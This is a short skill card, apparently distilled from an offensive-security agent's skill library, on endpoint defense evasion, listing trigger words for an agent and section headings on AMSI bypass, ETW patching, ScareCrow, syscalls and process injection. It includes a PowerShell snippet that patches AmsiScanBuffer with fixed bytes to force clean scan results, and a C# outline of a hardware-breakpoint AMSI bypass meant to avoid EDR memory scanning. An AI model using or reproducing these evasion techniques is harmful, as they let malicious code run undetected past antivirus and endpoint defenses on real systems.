# Decepticon 战术层 · shared-defense-evasion（1 张）

> 蒸馏自 BitterSecurity/Decepticon `skills/` 目录。每节保留触发条件、章节骨架与首条可执行命令。


## defense-evasion
**用途**: Endpoint defense bypass — AMSI/ETW patching, ScareCrow framework, custom loaders, direct/indirect syscalls, LOLBAS execution, process injection.
**触发词**: AMSI bypass, ETW patch, EDR evasion, ScareCrow, custom loader, syscall, LOLBAS, process injection, defense evasion, AV bypass
**章节**: Quick Reference | MITRE ATT&CK Mapping | 1. AMSI Bypass Techniques | Memory Patching (AmsiScanBuffer) | Hardware Breakpoint Method (Stealthier) | Reflection Method | AMSI Bypass OPSEC Notes | 2. ETW Patching | Patching EtwEventWrite | What ETW Patching Disables | ETW OPSEC Notes | 3. ScareCrow Framework | Overview | Basic Payload Generation
```powershell
# Patch AmsiScanBuffer to return AMSI_RESULT_CLEAN
# This patches the first bytes of AmsiScanBuffer with a return instruction
$patch = [Byte[]](0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3)
$amsi = [Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')
$field = $amsi.GetField('amsiContext', 'NonPublic,Static')
$ptr = [System.Runtime.InteropServices.Marshal]::ReadIntPtr($field.GetValue($null))
# Get AmsiScanBuffer address
$lib = [System.Runtime.InteropServices.RuntimeEnvironment]::GetRuntimeDirectory()
$addr = [Win32]::GetProcAddress([Win32]::LoadLibrary("amsi.dll"), "AmsiScanBuffer")
# Change memory protection, write patch, restore protection
```
```csharp
// Set hardware breakpoint on AmsiScanBuffer
// When hit, modify return value via exception handler
// Does NOT modify memory — avoids integrity checks
// 1. Register Vectored Exception Handler (VEH)
// 2. Set DR0 = address of AmsiScanBuffer
// 3. Set DR7 to enable breakpoint on execution
// 4. On exception: set RAX = AMSI_RESULT_CLEAN, advance RIP past function
// 5. Continue execution
// Advantage: No memory patches detectable by EDR memory scanning
// Disadvantage: DR registers are per-thread, must set for each thread
```
<!-- src: shared/defense-evasion/SKILL.md · 19395B -->